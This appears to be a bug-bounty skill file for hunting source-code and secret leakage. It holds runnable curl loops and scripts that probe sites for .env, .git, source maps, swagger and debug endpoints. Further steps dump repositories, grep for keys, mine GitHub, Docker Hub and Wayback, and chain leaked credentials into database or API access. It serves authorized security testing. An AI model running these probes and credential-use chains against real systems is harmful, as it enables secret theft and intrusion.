---
name: hunt-source-leak
description: Hunt source code and build artifact leakage — JavaScript source maps (.js.map) reconstructing TypeScript/ES6 source, Swagger/OpenAPI JSON endpoint discovery, .env/.git/wp-config exposure, webpack chunks with hardcoded secrets (Firebase/Datadog/Google Maps/AWS), directory listing + WEB-INF/META-INF Java source, exposed infra dashboards (Sidekiq/Prometheus/Elasticsearch/actuator/metrics), framework debug modes (Django/Laravel-Ignition/ASP.NET trace), verbose stack-trace/SQL errors, cloud bucket (S3/CDN) listing, external VCS/registry/CI & Wayback secret mining, image-processing uninitialized-memory leaks, HTTP-client credential-leak-on-redirect, robots.txt/security.txt recon, build-info files, asset-manifest.json API route discovery, .DS_Store file listing. Use at the START of every recon session — these findings often unlock the entire attack surface.
sources: hackerone_public, offensive_research
report_count: 50
---

# HUNT-SOURCE-LEAK — Source Code & Build Artifact Leakage

## Crown Jewel Targets

Source map exposing TypeScript source = see all API routes, auth logic, secrets. Swagger/OpenAPI JSON = complete API surface map.

**Highest-value findings:**
- **`.js.map` source maps** — reconstruct full TypeScript/ES6 source code → find hardcoded API keys, internal endpoints, auth logic bypasses
- **`swagger.json` / `openapi.json`** — complete REST API specification with all endpoints, parameters, auth schemes, and internal route names
- **`.env` / `.env.production`** — APP_KEY, DB_PASSWORD, API_KEY, SECRET_KEY in plaintext
- **`.git/` exposure** — `git clone` the entire source history → all past hardcoded secrets
- **`asset-manifest.json` / `_next/static/`** — all JS bundle paths → systematic source map discovery
- **`build-info` / `info.json`** — git commit hash, build timestamp, dependency versions → CVE targeting

---

## Phase 1 — Quick Wins (Run First)

```bash
# These 10 requests take <30 seconds and often yield Critical findings
for PATH in \
  "/.env" \
  "/.env.production" \
  "/.env.local" \
  "/.git/HEAD" \
  "/swagger.json" \
  "/api/swagger.json" \
  "/v1/swagger.json" \
  "/openapi.json" \
  "/api/openapi.json" \
  "/api-docs"; do
  STATUS=$(curl -s -o /tmp/sl_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] HIT: https://$TARGET$PATH"
    head -5 /tmp/sl_test
    echo "---"
  fi
done
```

---

## Phase 2 — Source Map Discovery

> **Always resolve the CURRENT build hash before testing, and again before
> re-verifying.** Bundle filenames are content-hashed, so they rotate on every
> deploy. A `.map` URL recorded yesterday can 404 today while the map is still
> fully exposed under a new name. **A 404 at the old URL is not remediation** —
> it is a new build.
>
> ```bash
> # ALWAYS derive the hash live, never reuse a recorded URL
> HASH=$(curl -s "https://$TARGET/" | grep -oE 'main\.[a-f0-9]+\.js' | head -1)
> curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
>   "https://$TARGET/static/js/${HASH}.map"
> ```
>
> **Lesson from an authorized engagement.** A large production map was found at
> `main.<hashA>.js.map`. On re-verification that URL returned a small HTML
> soft-404 and the finding was nearly closed as fixed. The bundle had rotated to
> `main.<hashB>.js` — and the map was still published at `main.<hashB>.js.map`,
> same size. Nothing had been remediated.
>
> Tell the client this explicitly in the report: **redeploying does not fix source
> map exposure.** Only `GENERATE_SOURCEMAP=false` (or stripping `.map` at deploy)
> plus a CDN purge closes it. A team that redeploys and re-checks the old link
> will wrongly declare victory.
>
> Same rule applies to any content-hashed artifact: chunk files, CSS maps,
> `asset-manifest.json`, and staging equivalents.

```bash
# Step 1: Get asset manifest to find all JS bundle paths
curl -s "https://$TARGET/asset-manifest.json" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/static/js/main.*.js" 2>/dev/null | head -3

# Next.js
BUILD_ID=$(curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+')
curl -s "https://$TARGET/_next/static/$BUILD_ID/_buildManifest.js" | head -5

# Step 2: For each JS bundle, check for source map reference at end of file
for JS_URL in $(curl -s https://$TARGET/ | grep -oP 'src="[^"]*\.js"' | sed 's/src="//;s/"//'); do
  LAST_LINE=$(curl -s "https://$TARGET$JS_URL" | tail -1)
  echo "$LAST_LINE" | grep -q "sourceMappingURL" && echo "[+] Source map: $JS_URL"
done

# Step 3: Download and reconstruct source from .map files
JS_URL="https://$TARGET/static/js/main.abc123.js"
MAP_URL="${JS_URL}.map"
curl -s "$MAP_URL" | python3 -c "
import sys, json, os
data = json.load(sys.stdin)
sources = data.get('sources', [])
contents = data.get('sourcesContent', [])
for i, (src, content) in enumerate(zip(sources, contents)):
    if content:
        path = '/tmp/sourcemap_extract/' + src.replace('../','').replace('./',''). replace('webpack://','')
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, 'w') as f:
            f.write(content)
        print(f'[+] Extracted: {src}')
"

# Step 4: Grep extracted source for secrets
grep -r "API_KEY\|SECRET\|PASSWORD\|TOKEN\|PRIVATE" /tmp/sourcemap_extract/ 2>/dev/null
grep -r "process\.env\." /tmp/sourcemap_extract/ 2>/dev/null | grep -v "NEXT_PUBLIC_" | head -20
grep -r "http://internal\|localhost\|127\.0\.0\.1\|10\.\|172\.\|192\.168" /tmp/sourcemap_extract/ 2>/dev/null | head -20
```

---

## Phase 3 — Swagger / OpenAPI Discovery

```bash
# Common paths
SWAGGER_PATHS=(
  "/swagger.json" "/swagger.yaml" "/swagger/"
  "/api/swagger.json" "/api/swagger.yaml"
  "/v1/swagger.json" "/v2/swagger.json" "/v3/swagger.json"
  "/openapi.json" "/openapi.yaml"
  "/api/openapi.json" "/api-docs" "/api-docs.json"
  "/api/v1/swagger.json" "/api/v2/swagger.json"
  "/rest/swagger.json" "/rest/api-docs"
  "/.well-known/openapi.json"
  "/graphql/schema.json"
)

for PATH in "${SWAGGER_PATHS[@]}"; do
  STATUS=$(curl -s -o /tmp/swagger_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] Found: https://$TARGET$PATH"
    # Extract all API paths from swagger
    python3 -c "
import sys, json
try:
    d = json.load(open('/tmp/swagger_test'))
    paths = list(d.get('paths', {}).keys())
    print(f'Endpoints: {len(paths)}')
    print('\n'.join(sorted(paths)))
except: pass
" | head -50
  fi
done
```

---

## Phase 4 — .git Exposure

```bash
# Check if .git directory is accessible
curl -s "https://$TARGET/.git/HEAD" | grep -q "ref:" && echo "[+] .git exposed!"

# If exposed, reconstruct repo
# Tool: git-dumper
pip3 install git-dumper
git-dumper "https://$TARGET/.git/" /tmp/dumped-repo/

# Grep for secrets in all git history
cd /tmp/dumped-repo && \
  git log --all --oneline 2>/dev/null | head -20
  git grep -i "password\|secret\|api_key\|token" $(git rev-list --all) 2>/dev/null | head -30

# trufflehog on git history
trufflehog git file:///tmp/dumped-repo/ 2>/dev/null | head -50
```

---

## Phase 5 — Forgotten Files & Debug Endpoints

```bash
# Build artifacts and debug files
DEBUG_PATHS=(
  "/build-info.json" "/build/build-info.json"
  "/info" "/actuator/info" "/api/info"
  "/version" "/api/version" "/_version"
  "/health" "/status" "/ping"
  "/robots.txt" "/security.txt" "/.well-known/security.txt"
  "/sitemap.xml" "/manifest.json" "/browserconfig.xml"
  "/crossdomain.xml" "/clientaccesspolicy.xml"
  "/phpinfo.php" "/info.php" "/test.php"
  "/server-status" "/server-info" "/.htaccess"
  "/web.config" "/applicationHost.config"
  "/WEB-INF/web.xml" "/META-INF/MANIFEST.MF"
  "/package.json" "/composer.json" "/Gemfile"
  "/Dockerfile" "/docker-compose.yml" "/.dockerenv"
)

for PATH in "${DEBUG_PATHS[@]}"; do
  STATUS=$(curl -s -o /tmp/debug_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] Found: https://$TARGET$PATH ($STATUS, $(wc -c < /tmp/debug_test) bytes)"
    head -3 /tmp/debug_test
    echo "---"
  fi
done
```

---

## Phase 6 — .DS_Store File Listing

```bash
# .DS_Store files on macOS-deployed web servers reveal directory structure
curl -s "https://$TARGET/.DS_Store" | xxd | head -10

# Parse .DS_Store to extract filenames
pip3 install ds_store
python3 -c "
from ds_store import DSStore
with DSStore.open('/tmp/ds_store_test', 'r') as d:
    for entry in d:
        print(entry.filename)
"

# Recursive .DS_Store enumeration
# Tool: https://github.com/lijiejie/ds_store_exp
python3 ds_store_exp.py "https://$TARGET/"
```

---

## Phase 7 — webpack Chunk Analysis

```bash
# Download and analyze webpack chunks for hardcoded values
# Find chunk files
curl -s https://$TARGET/ | grep -oP '"[^"]*\.chunk\.js"' | tr -d '"' | while read chunk; do
  echo "Analyzing: $chunk"
  curl -s "https://$TARGET$chunk" | \
    grep -oE '"(api_key|apiKey|secret|password|token|key)"\s*:\s*"[^"]+"' | head -5
done

# Also grep for internal hostnames
curl -s "https://$TARGET/static/js/main.*.js" | \
  grep -oE '"(https?://[^"]*internal[^"]*|http://[^"]*localhost[^"]*)"' | sort -u

# Check for Base64-encoded secrets
curl -s "https://$TARGET/static/js/main.*.js" | \
  grep -oP '"[A-Za-z0-9+/]{30,}={0,2}"' | while read b64; do
  DECODED=$(echo "$b64" | tr -d '"' | base64 -d 2>/dev/null)
  echo "$DECODED" | grep -iE "key|secret|password|token" && echo "  B64: $b64"
done
```

---

## Techniques From Disclosed Paid Reports (HackerOne)

Mined from disclosed, paid reports. Phases 1-7 above cover source maps, swagger, `.git`,
`.DS_Store`, webpack chunks and backup files well — these are the methods they *don't* cover,
or cover weakly. Each is self-contained: paths, detection, and the report(s) it came from.

### T1 — JS bundle secrets beyond source maps (Firebase / Datadog / Maps / cloud keys)
Even without a `.map`, hardcoded config objects and keys sit in plain bundles. Grep every served
JS for these specific, high-signal patterns — they are repeatedly paid:

```bash
# Pull all JS, then pattern-hunt (run after Phase 2 bundle discovery)
grep -rEi 'apiKey["'\'' :=]+AIza[0-9A-Za-z_-]{35}' .          # Google API key (Maps/Firebase)
grep -rEi 'firebaseConfig|authDomain|databaseURL|messagingSenderId|storageBucket' .  # Firebase config block
grep -rEi 'dd[_-]?api[_-]?key|datadoghq\.com|DD_API_KEY' .    # Datadog
grep -rEi 'AKIA[0-9A-Z]{16}|aws_secret_access_key' .          # AWS access/secret
grep -rEi 'sk_live_|pk_live_|rk_live_|xox[baprs]-' .          # Stripe / Slack tokens
grep -rEio 'https?://[a-z0-9.-]*(internal|intranet|corp|admin|staging|dev)[a-z0-9.-]*' .
```
- **Validate the key, don't just report it.** A Google Maps key is only a bug if an unrestricted
  billable API accepts it: `curl "https://maps.googleapis.com/maps/api/staticmap?center=0,0&zoom=1&size=1x1&key=KEY"` → 200 image = abusable. Firebase config → test open `databaseURL/.json` read.
- Firebase config alone is *designed* to be public; escalate only if DB/Storage rules are open.
- Reports: Google Maps key in `index.js` [$500] (3250315); Datadog keys in JS (2307933); Firebase creds in JS (1351326); SonarQube+Docker creds+internal IPs in JS (2312609); service tokens baked into webpack via env (1717210).

### T2 — Dynamically generated / per-user JS cross-origin leak
A JS file whose *contents depend on the logged-in viewer's session* (e.g. embeds the current
user's id/username/email) is a cross-origin data leak: an attacker page `<script src>`-imports it
and reads the globals it defines, bypassing SOP (no CORS needed for classic script include).
- **Detect:** request a known authenticated JS asset with cookies vs. without — if the body
  changes with identity (contains your username/id/CSRF token), it is dynamic.
- **PoC:** host `<script src="https://target/that-file.js"></script>` on attacker origin; read the
  variable it sets. Report the exact field disclosed.
- Report: cross-domain leak of X username/userID via dynamically generated JS [$1500] (2244229).

### T3 — Exposed directory listing → source & backups (incl. WEB-INF/META-INF)
Autoindex (`Index of /`) hands over the whole tree: backups, config, DB dumps, source. A `403` on
the root does **not** mean subpaths are protected.

```bash
for P in / /backup/ /old/ /files/ /uploads/ /scripts/ /assets/ /static/ \
         /WEB-INF/ /META-INF/ /WEB-INF/web.xml /WEB-INF/classes/ /includes/ /tmp/; do
  curl -s "https://$TARGET$P" | grep -qiE 'Index of|Directory listing|<title>Index' \
    && echo "[+] LISTING: $P"
done
```
- Java apps: `/WEB-INF/` and `/META-INF/` often expose `web.xml`, `.class`/`.jar` → decompile for
  source + DB creds, even when `/` returns 403 (access control only on the top path).
- Reports: full server exposure w/ DB creds + backups via listing (3584078); Bitmoji source via
  `/WEB-INF/` `/META-INF/` listing [$1000] (301812); directory listing recon (3011146, 1948562).

### T4 — Cloud storage bucket / CDN listing (S3, GCS, Azure)
Public-readable buckets and raw CDN XML listings leak config, JSON, object hashes.

```bash
# S3: list keys if bucket is world-listable
curl -s "https://BUCKET.s3.amazonaws.com/"            # <ListBucketResult> = listable
curl -s "https://BUCKET.s3.amazonaws.com/?list-type=2"
aws s3 ls s3://BUCKET --no-sign-request               # unauthenticated listing
# CDN / vhost returning raw object XML (Key/ETag/Size) = recon of underlying store
curl -s "https://cdn.$TARGET/" | grep -E '<Key>|<ETag>|ListBucketResult'
```
- Bucket name is often in a JS bundle or a CDN URL (`cdn2.<target>.co` → bucket `<target>-cdn-2`).
- Check write/delete too (bucket-takeover risk) but do not destroy data.
- Reports: open S3 bucket, full list/read/download [$100] (1474017); public S3 exposing JSON/config
  (3382796); CDN endpoint leaking XML metadata incl. ETag object hashes (3346375).

### T5 — Framework debug mode & verbose stack traces
Debug pages leak settings, DB creds, source snippets, internal paths, and sometimes RCE.

| Stack | Trigger / path | Leak |
|-------|----------------|------|
| **Laravel** | `/_ignition/execute-solution`, force any 500 | `.env`, APP_KEY; CVE-2021-3129 → RCE |
| **Django** | force 500 / bad param with `DEBUG=True` | settings, DB creds, paths, installed apps |
| **ASP.NET** | `trace.axd`, `elmah.axd`, `customErrors=Off` | session IDs, physical paths, cookies, error log |
| **Rails/PHP** | duplicate/overflow input, bad ID → 500 | full SQL query + table schema + absolute paths |
| **Spring Boot** | `/actuator/env`, `/actuator/heapdump`, `/beans`, `/mappings` | env secrets, beans, routes, heap |

```bash
for P in /_ignition/health-check /actuator/env /actuator/heapdump /trace.axd /elmah.axd \
         /server-status /CFIDE/administrator/ ; do
  curl -s -o /dev/null -w "%{http_code} $P\n" "https://$TARGET$P"; done
# Induce verbose errors: send a non-existent numeric ID, a string where int expected,
# an over-long value, or a duplicate unique key, then read the response for SQL/paths.
```
- Reports: Laravel Ignition CVE-2021-3129 [RCE] (2765259); Django debug disclosure (1561377, 2201370, 2965143); ASP.NET trace enabled (2928785); 500 → SQL/schema leak (1272095, 1082891); stacktrace+SQL on calendar edit (2108342); Spring Boot actuator internals (1662474).

### T6 — Exposed infra dashboards & metrics endpoints
Unauth management UIs/metrics are standalone findings and recon goldmines.

```bash
for P in /sidekiq /admin/sidekiq /prometheus /metrics /actuator/prometheus \
         /_cluster/health /_cat/indices /_search /kibana /grafana /haproxy?stats \
         /server-status /server-info /nginx_status /debug/pprof/ /solr/ ; do
  curl -s -o /dev/null -w "%{http_code} %{size_download} $P\n" "https://$TARGET$P"; done
```
- Elasticsearch (`:9200/_cat/indices`, `/_search`) and MongoDB health/log endpoints dump data +
  schema; Prometheus/`/metrics` leak internal hostnames, versions, request paths.
- Reports: Sidekiq dashboard exposed (1405673); Prometheus exposed (1200583); Elasticsearch open no-auth (2231261); MongoDB query logs + schema via health endpoint (3249406); HAProxy stats panel (1884372); `/metrics` disclosure (1365076).

### T7 — External secret mining: GitHub / Docker Hub / CI logs / Wayback
The secret is often not on the web server at all. Mine the org's public footprint. (Live `.git` on
the host → Phase 4; this is the *external* corpus.)

```bash
# GitHub org + members: commits, gists, forks
trufflehog github --org=TARGETORG --only-verified
# Docker Hub images (secrets baked into layers / history)
docker pull targetorg/image:tag && docker history --no-trunc targetorg/image:tag
dive targetorg/image:tag        # or: docker save ... | tar -x → grep layers for keys/.env/config.json
trufflehog docker --image=targetorg/image:tag
# CI/CD public build logs (Netlify/CircleCI/GH-Actions/Travis) often echo tokens
#   → grep raw log URLs for AKIA / Bearer / token= / _TOKEN=
# Wayback / archive: old URLs that embedded keys or tokens before they were removed
waybackurls $TARGET | tee wb.txt
gau $TARGET | grep -Ei 'key=|token=|secret|apikey|access_token|\.env|config\.json|\.sql|\.bak'
curl -s "http://web.archive.org/cdx/search/cdx?url=$TARGET/*&output=text&fl=original&collapse=urlkey" | grep -Ei 'key|token|secret|\.env|\.json'
```
- A 404 today does not undo a token archived by Wayback during its validity window — still report +
  advise rotation.
- Reports: Netlify token in Mozilla CI logs [full account] (2915647); Sentry token in Docker Hub image (2412983); API token in GitHub commit → telemetry access (2735646); CircleCI forked-PR secret leak (794407); API keys valid via Wayback (1639011); PayPal/Stripe keys indexed in web archive (2380084); PII token archived by Wayback (3210022).

### T8 — Secrets leaked to third parties (analytics / telemetry / CSP / Referer)
Sensitive tokens placed in URLs or page-event payloads leak to Segment/GA/Bing/CSP-report sinks and
to the next host via `Referer`.
- **Detect:** load the sensitive flow (password-reset, invite, email-verify) with DevTools Network
  open; filter for `segment`, `google-analytics`, `bing`, `/csp-report`, `sentry`. If the full
  reset/invite token or email appears in any outbound request → leak.
- Also check `Referer:` carried to third-party assets when the current URL contains the token.
- Reports: live password-reset token sent to Segment on page load [$200] (4000185); reset token to
  CSP reporting endpoint (1626281); private invite links leaked to analytics [$500] (1491127);
  invitation token to bat.bing.com (301526).

### T9 — WordPress / CMS & resource-variant info disclosure
CMS defaults and format-variant tricks dump users and internals with no auth.

```bash
curl -s "https://$TARGET/wp-json/wp/v2/users/"            # WP: enumerate usernames/authors
curl -s "https://$TARGET/wp-json/oembed/1.0/embed?url=https://$TARGET/"
curl -s "https://$TARGET/author-sitemap.xml"               # WP author leak
curl -s "https://$TARGET/wp-content/debug.log"             # WP debug log (paths, PII)
curl -s "https://$TARGET/PAGE.json" ; curl -s "https://$TARGET/PAGE.1.json"   # AEM .json/.1.json dump
curl -s "https://$TARGET/secure/QueryComponent!Default.jspa"  # Jira CVE-2020-14179 field/SLA names
```
- **Resource-variant trick:** append `.json` / `.xml` / `.1.json` / `.infinity.json` to a page or
  object URL — many frameworks (AEM, Rails `:id.json`, SPA detail endpoints) serve the full object,
  including fields the HTML hides, with weaker/no authz.
- Reports: WP `/wp-json/wp/v2/users` enumeration (1735586, 1663363, 1784999); AEM `/.1.json`
  internal usernames/webroot (1939272); Jira QueryComponent CVE-2020-14179 (1336397, 1278977);
  private assets via JSON response variant (1424291).

### T10 — GraphQL over-fetch / introspection
GraphQL schemas expose hidden types and aggregation leaks even when the UI hides data.

```bash
# Introspection dump
curl -s "https://$TARGET/graphql" -H 'content-type: application/json' \
  -d '{"query":"query{__schema{types{name fields{name}}}}"}'
```
- Query private/hidden list fields (`shopApps`, user `email`), or abuse `aggs`/aggregate args that
  compute over records you can't read directly to exfiltrate private values.
- Reports: `shopApps` returns all apps incl. private [$1900] (1085332); private data via GraphQL
  `aggs` on search (1838329); private email via GraphQL by username (972355).

### T11 — Uninitialized-memory leak via server-side image/file processing
Upload a crafted image (avatar/thumbnail) that drives an old image library into leaking heap/stack
memory into the output — memory that can contain other users' data, AWS keys, session cookies.
- **Vectors:** outdated `librsvg` (crafted SVG), ImageMagick/Imagick (SVG `xlink:href`, HEIC,
  `MSL`), LibreOffice thumbnailing of Office files.
- **Detect:** upload the crafted file as an avatar, download the generated preview, and inspect raw
  bytes (`xxd`/`strings`) for stray credentials/cookies/other-tenant fragments. Repeat — leaked
  bytes vary per render.
- Reports: AWS keys + user cookies via uninitialized memory in outdated librsvg (Basecamp) [$8868]
  (2107680); HEIC preview invokes Imagick → arbitrary file read/SSRF (1261413); LibreOffice Office
  thumbnail → internal Slack AWS credential [$4000] (671935).

### T12 — HTTP-client credential leak on redirect (code / dependency audit)
When auditing a library or an app that uses one as an HTTP client, check that sensitive headers are
stripped on cross-origin / cross-port / cross-scheme / protocol-downgrade redirects. Repeatedly paid
across curl/undici/guzzle.
- **Anti-pattern:** `Authorization`, `Cookie`, `Proxy-Authorization`, `x-auth-token` forwarded to a
  redirect target that differs in host **or port or scheme**; `.netrc` password sent to a redirect
  host matching only part of the entry.
- **Detect dynamically:** set up server A that 302-redirects to attacker server B (different
  origin/port); send an authed request through the client; capture on B whether the secret header
  arrived.
- Reports: curl `.netrc` + redirect credential leak [$505] (2894283) / CVE-2024-11053 (2829063);
  undici `Proxy-Authorization` not cleared on cross-origin redirect [$420] (2451113, 2408074);
  undici cookie not cleared cross-origin [$405] (2243710); curl auth/cookie leak on redirect to
  different port CVE-2022-27776 [$480] (1551591); guzzle `Authorization` kept on HTTP downgrade
  (1604606).

### T13 — Debug/log/history files & leftover dev artifacts (path additions)
Add these concrete, repeatedly-paid paths to the Phase 5 fuzz list:
```
/wp-content/debug.log  /storage/logs/laravel.log  /logs/  /logfiles/  /debug.log
/.bash_history  /.zsh_history  /.vscode/launch.json  /.vscode/settings.json
/install.php  /setup.php  /config.json  /config/database.yml  /dump.sql  /db.sql
```
- F5 BIG-IP backend cookie decodes to internal IP:port/pool name (report 1211094); origin-IP
  disclosure via crafted `Range`/malformed request in CDN response headers (1803659) → chain to
  Cloudflare-bypass direct-to-origin attacks.
- Reports: WP debug.log w/ paths+PII (3318295, 3063026); debug file w/ plaintext DB dump (3019290);
  `.bash_history` server config (801437); logfiles dir login logs (1239633); `.vscode/launch.json`
  (2997774); Drupal `install.php` re-install exposure (1844674).

---

## Chain Table

| Source leak finding | Chain to | Impact |
|--------------------|----------|--------|
| Source map with API key | Use key directly → API access | High/Critical |
| Source map with auth logic | Find auth bypass route | Critical |
| Swagger → internal endpoints | Test undocumented admin routes | High |
| .git exposed | Full source history → all past secrets | Critical |
| build-info with git hash | CVE targeting exact version | High |
| .env with DB_PASSWORD | Direct database access | Critical |

---

## Tools

```bash
# git-dumper (reconstruct exposed .git)
pip3 install git-dumper
git-dumper "https://target.com/.git/" /tmp/repo/

# sourcemap-explorer (visualize what's in bundles)
npm install -g source-map-explorer
source-map-explorer main.js

# unwebpack-sourcemap (extract all source files)
npm install -g unwebpack-sourcemap

# trufflehog (secret scanning)
trufflehog filesystem /tmp/repo/
```

---

## Validation

✅ Source map: reconstructed TypeScript source contains API endpoints or hardcoded secrets
✅ Swagger: JSON contains internal endpoints not visible in UI
✅ .git exposed: git-dumper successfully clones repo, secrets in history
✅ .env exposed: DATABASE_URL, API_KEY, SECRET_KEY visible in plaintext

**Severity:**
- .env with credentials: Critical
- .git with secrets in history: Critical
- Source map with secrets: High
- Swagger with internal routes: Medium-High
- robots.txt only: Informational

## PortSwigger gap-fill (2026-09-05)
Additional disclosure sources: **developer comments** in HTML/JS (grep rendered pages + bundles for
`<!--`, `TODO`, creds, internal hosts); **backup/temp files** (`.bak`, `.old`, `~`, `.swp`,
`file.php.txt`, `.zip`, `index.php.save`) — fuzz known filenames with a backup-extension list;
**exposed VCS** (`.git/`, `.svn/`, `.hg/` → dump history with git-dumper for source + secrets).

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### Discourse Backup Disclosure: A Rails send_file Quirk (2025)
- **What:** Rails `send_file` quirk allows downloading backup files that should be access-controlled
- **When to use:** Rails apps with admin backup/export features, or any app using `send_file` for protected downloads
- **Key insight:** `send_file` in Rails can be bypassed by path manipulation when the web server (nginx) is configured to serve static files directly; predictable backup filenames + direct URL access bypasses Rails-level auth checks
- URL: https://projectdiscovery.io/blog/discourse-backup-disclosure-rails-send_file-quirk

### Leaking Secrets From GitHub Actions (2023)
- **What:** comprehensive catalog of secret exfiltration from GitHub Actions runners via environment, files, network, and memory
- **When to use:** target org has public GitHub repos with Actions workflows — leaked secrets may include API keys, deploy tokens, cloud credentials
- **Key insight:** `/proc/self/environ` dumps runner secrets; `ACTIONS_RUNTIME_TOKEN` grants artifact API access; workflow logs may contain masked secrets recoverable via base64/hex encoding; memory dumps of runner processes expose unmask secrets
- URL: https://karimrahal.com/2023/01/05/github-actions-leaking-secrets/

### Unauthorized Google Maps API Key Usage Cases (2020)
- **What:** catalog of what an unrestricted Google API key can access — billing impact beyond just Maps
- **When to use:** when you find a Google API key in source/config (check all 30+ Google API surfaces, not just Maps)
- **Key insight:** an unrestricted API key can access Maps, Places, Directions, Geocoding, Street View, Custom Search, FCM push notifications, and more — each billable; test with `https://maps.googleapis.com/maps/api/staticmap?center=0,0&zoom=1&size=100x100&key=KEY`
- URL: https://ozguralp.medium.com/unauthorized-google-maps-api-key-usage-cases-and-why-you-need-to-care-1ccb28bf21e
